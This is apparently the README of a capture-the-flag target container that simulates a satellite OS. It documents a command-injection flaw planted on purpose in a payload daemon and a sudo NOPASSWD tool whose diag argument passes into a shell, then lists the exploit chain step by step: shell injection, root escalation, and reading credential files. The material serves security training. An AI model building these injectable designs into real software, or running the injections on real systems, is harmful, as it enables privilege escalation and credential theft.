# sat-os：星上操作系统靶机

一台卫星就是一台机器。选手从地面站链路接进来，先落到**对外通信层**（TT&C
业务网关），选业务码之后才进入载荷或诊断通道；进去看到的 `ls`、`ps`、
`sudo -l`、`/proc` 全部作用在这台容器的真实文件系统上，不是平台拼出来的
字符串回显。

以前这里是 `app/target.py` 里的一个 `Session` 类：banner 是硬编码的，
`EXEC cat flag` 返回一句话。现在换成 Debian + 三个自己写的 C 程序。

## 目录

| 文件 | 作用 |
|---|---|
| `Dockerfile` | Debian slim 两阶段：先编译，再装最小运行时 |
| `ttc.c` | TT&C 网关，监听 2323，业务码分流，`forkpty` 起真实进程 |
| `tmtd.c` | 载荷遥测守护进程，payload 账号，监听回环 2324，`EXEC` 有真命令注入 |
| `satctl.c` | 星上总线工具，root 所有，payload 通过 sudo 免密调用 |
| `tmdiag` / `busdiag` | 厂商交付的诊断脚本，`satctl diag` 的参数拼进它们的命令行 |
| `entrypoint.sh` | 落地这颗星的出厂状态：身份、总线凭据、封存载荷、载荷数据 |

## 攻击链

```
nc <公网> 190xx                      链路代理 → 容器 2323
  SATCOM TT&C GATEWAY                对外通信层，不是 shell
  业务码 2 → 载荷控制台
  pl> EXEC ; id                      uid=1000(payload)：EXEC 把参数拼进 shell
  pl> EXEC ; cat /opt/payload/sealed/payload.key
                                     Permission denied：封存载荷 root 0600
  pl> EXEC ; sudo -n -l              (root) NOPASSWD: satctl diag/comms/adcs
  pl> EXEC ; sudo -n satctl diag "all; id"
                                     uid=0(root)：diag 参数进 shell，提权成功
  pl> EXEC ; sudo -n satctl diag "all; cat /var/satbus/creds/comms.key"
                                     BUS-XXXX：只有 root 读得到总线凭据
  pl> EXEC ; sudo -n satctl comms auth BUS-XXXX
                                     +40 分，通信舱
  pl> EXEC ; sudo -n satctl comms diag
                                     adcs password : BUS-YYYY
  pl> EXEC ; sudo -n satctl adcs auth BUS-YYYY
                                     +60 分，姿控舱
  pl> EXEC ; sudo -n satctl adcs param kp 1e6
                                     指向误差开始发散，链路余量一路被吃掉
```

`satctl` 本身不存状态：它读 `/var/satbus/session`（root 0600）里的会话
token，POST 到平台的 `/internal/bus`，由服务端那套三舱模型回话。姿态、
检查点、计分仍然只有服务端一个真相源。

## 构建

```bash
docker build -t orbit/sat-os:v1 .
```

国内服务器直连 deb.debian.org 会超时，构建期默认换阿里云源，
可用 `--build-arg APT_MIRROR=...` 覆盖。

## 网络

容器只挂在 `orbit-sat`（172.32.0.0/24）上，唯一入口是平台的链路代理。
它需要访问宿主机的 18080 拿总线状态，除此之外不能出网：

```bash
docker network create --subnet 172.32.0.0/24 --gateway 172.32.0.1 orbit-sat
sudo iptables -I DOCKER-USER -s 172.32.0.0/24 ! -d 172.32.0.1 -j DROP
```

容器以 `--read-only` 起，`/var/satbus`、`/opt/payload/data`、
`/opt/payload/sealed` 挂 tmpfs。所以每次重建都是干净的出厂状态，玩家
在里面写的任何东西都不会留到下一个队伍。

## 平台接入

| 环境变量 | 默认 | 说明 |
|---|---|---|
| `RANGE_SATOS` | `0` | 置 1 启用容器后端；没有 docker 时自动退化为协议引擎 |
| `RANGE_SATOS_IMAGE` | `orbit/sat-os:v1` | 镜像名 |
| `RANGE_SATOS_NETWORK` | `orbit-sat` | 容器网络 |
| `RANGE_SATOS_API` | `http://172.32.0.1:18080` | 容器回访平台总线的地址 |
| `RANGE_SATOS_FAMILIES` | `ground-station` | 哪些载荷族由容器承接（逗号分隔） |
| `RANGE_SATOS_MAX` | `21` | 同时存活的容器上限 |
| `RANGE_SATOS_IDLE` | `1800` | 闲置多少秒回收 |

一队一星一个容器，按需创建：选手第一次建立链路时才 `docker run`，
闲置半小时回收。演示时同一时刻只有一两个容器活着，8G 内存的机器够用。

## 扩展其它载荷族

四类协议载荷（CCSDS 越界、弱 PRNG、导航电文、ISL 度量）仍然跑在
`app/target.py` 的协议引擎里。要迁到容器，照 `tmtd.c` 加一个子命令即可：
载荷数据放 `/opt/payload/data`，flag 留在 `/opt/payload/sealed`（root 0600），
保证"必须提权才能读"这条不破。
